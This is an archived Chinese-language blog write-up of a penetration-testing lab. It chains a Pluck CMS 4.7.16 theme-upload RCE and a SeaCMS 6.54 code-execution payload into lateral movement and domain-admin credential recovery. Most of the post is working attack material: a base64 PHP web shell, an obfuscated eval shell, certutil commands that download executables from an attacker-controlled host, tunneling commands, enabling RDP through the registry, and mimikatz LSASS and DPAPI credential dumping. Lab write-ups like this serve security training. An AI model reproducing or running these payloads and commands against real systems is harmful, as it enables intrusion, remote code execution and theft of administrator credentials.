---
title: cyber-lab14
author: luo-kaihong
blog_name: zhizuijimi
blog_url: https://luo-kaihong.github.io/
source_url: https://luo-kaihong.github.io/p/cyber-lab14
published_at: '2026-02-07'
archived_at: '2027-01-01'
category: 04-vuln-research
tags:
- emo
summary: lab14 Pluck-CMS-Pluck-4.7.16 远程代码执行漏洞 访问页面，点击admin，爆破登录密码（有次数限制），测出是弱口令cslab，是Pluck CMS 4.7.16，直接打\nPluck-CMS-Pluck-4.7.16
  远程代码执行漏洞（CVE-2022-26965） - Susen - 博客...
license: 版权归原作者所有
content_hash: sha256:087deb3e657a94c3f3de8ab2acdbef412ce23c86f782786a1c0737f173df135d
---

> **原文标题**：cyber-lab14
> **作者 / 博客**：luo-kaihong（[zhizuijimi](https://luo-kaihong.github.io/)）
> **原文链接**：<https://luo-kaihong.github.io/p/cyber-lab14>
> **发布日期**：2026-02-07 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

# lab14

## Pluck-CMS-Pluck-4.7.16 远程代码执行漏洞

访问页面，点击admin，爆破登录密码（有次数限制），测出是弱口令cslab，是Pluck CMS 4.7.16，直接打

[Pluck-CMS-Pluck-4.7.16 远程代码执行漏洞（CVE-2022-26965） - Susen - 博客园](https://www.cnblogs.com/Susen/p/18868857)

![image-20260208204856992](./images/01.webp)

下一个合法主题https://github.com/billcreswell/redline-theme

修改一下`info.php`

```
<?php
file_put_contents('2.php', base64_decode('PD9waHAgc3lzdGVtKCRfR0VUWzFdKTs/Pg=='));
?>

//<?php system($_GET[1]);?>
```

然后再压缩成压缩包上传上去

![image-20260208205103726](./images/02.webp)

蚁剑连不上，懒得看杀软，直接远程下载免杀马，烂土豆提权直接拿flag

```
http://10.0.0.34/2.php?1=certutil -urlcache -split -f http://172.16.233.2/EKA.exe
```

![image-20260208205901755](./images/03.webp)

上传文件不方便，直接上一个php免杀马

```gdscript3
<?php class G00KnK24 { public function __construct($Hj4HK){ @eval("/*Z#￥h*u@!h2248M4668*/".$Hj4HK."/*Z#￥h*u@!h2248M4668*/"); }}new G00KnK24($_REQUEST['1']);?>
```

```
http://10.0.0.34/2.php?1=certutil -urlcache -split -f http://172.16.233.2/shell.php
```

## Seacms 6.54 任意代码执行漏洞分析+正向转发上线网络分离免杀cs

上传fscan以及stowaway（记得cs关杀毒）

```
windows_x64_admin.exe -l 172.16.233.2:8000 -s 123
win_agent.exe -c 172.16.233.2:8000 -s 123 --reconnect 8
```

![image-20260208214246198](./images/04.webp)

```
10.5.8.43	外网机（拿下）
10.5.8.50	DC 域控
10.5.8.88	cslab 存在web服务
```

[Seacms 6.54 & 6.55 任意代码执行漏洞分析 - 简书](https://www.jianshu.com/p/8d878330a42f)

```
POST /search.php HTTP/1.1
Host: 10.5.8.88
Content-Type: application/x-www-form-urlencoded
Content-Length: 203

searchtype=5&searchword={if{searchpage:year}&year=:e{searchpage:area}}&area=v{searchpage:letter}&letter=al{searchpage:lang}&yuyan=({searchpage:jq}&jq=($_P{searchpage:ver}&ver=OST[x]))&x=system('whoami');
```

![image-20260208214843210](./images/05.webp)

```
certutil -urlcache -split -f http://10.5.8.43/DRX.exe
DRX.exe http://10.5.8.43/DRX.txt
connect 10.5.8.88
```

![image-20260208221730810](./images/06.webp)

正向连接有好处，一是如果内网不出网，反连就不行了，二就是这样子分离免杀马与监听器不用总是生成

## DPAPI 凭据解密

打域控一般都先看看同一域中的主机有没有什么信息，一般自己创建用户的RDP都会少些东西，我们查看一下windows自动登录配置

```
shell reg query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

![image-20260208230023474](./images/07.png)

是管理员权限，还有密码，那么就可以RDP登录本地管理员的账号了

```
REG ADD "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
```

```
administrator/Sea@asd
```

查找保存的远程连接 TERMSRV/10.5.8.50 的域管密码、查找凭证

![image-20260208223428788](./images/08.png)

```
811292CB3B95926F7EA2D46FEB2A7ADB
```

获取`guidMasterKey`，上传猕猴桃，打

```
dpapi::cred /in:C:\Users\Administrator\AppData\Local\Microsoft\Credentials\811292CB3B95926F7EA2D46FEB2A7ADB
```

![image-20260208224347143](./images/09.webp)

```
{2e550db8-ab33-407c-8a29-120d38c9d711}
```

通过LSASS进程获取对应的MasterKey

```
shell C:\Users\administrator\Desktop\mimikatz.exe "privilege::debug" "sekurlsa::dpapi" "exit"
```

![image-20260208224851754](./images/10.webp)

```
24b089facc24b9f698931a52411c777ed146efe5f0248fd0d4b1844f1d441b9970ad86c006627e49b0e8c94179f0b4a8f509f9d8af5af3569faa21d9c56068a9
```

最后进行解密,在猕猴桃打（奇怪，我在cs打竟然不行）

```
dpapi::cred /in:C:\Users\Administrator\AppData\Local\Microsoft\Credentials\811292CB3B95926F7EA2D46FEB2A7ADB /masterkey:24b089facc24b9f698931a52411c777ed146efe5f0248fd0d4b1844f1d441b9970ad86c006627e49b0e8c94179f0b4a8f509f9d8af5af3569faa21d9c56068a9
```

![image-20260208225645359](./images/11.webp)

```
administrator/cs1ab@qs
```

![image-20260208230258091](./images/12.webp)
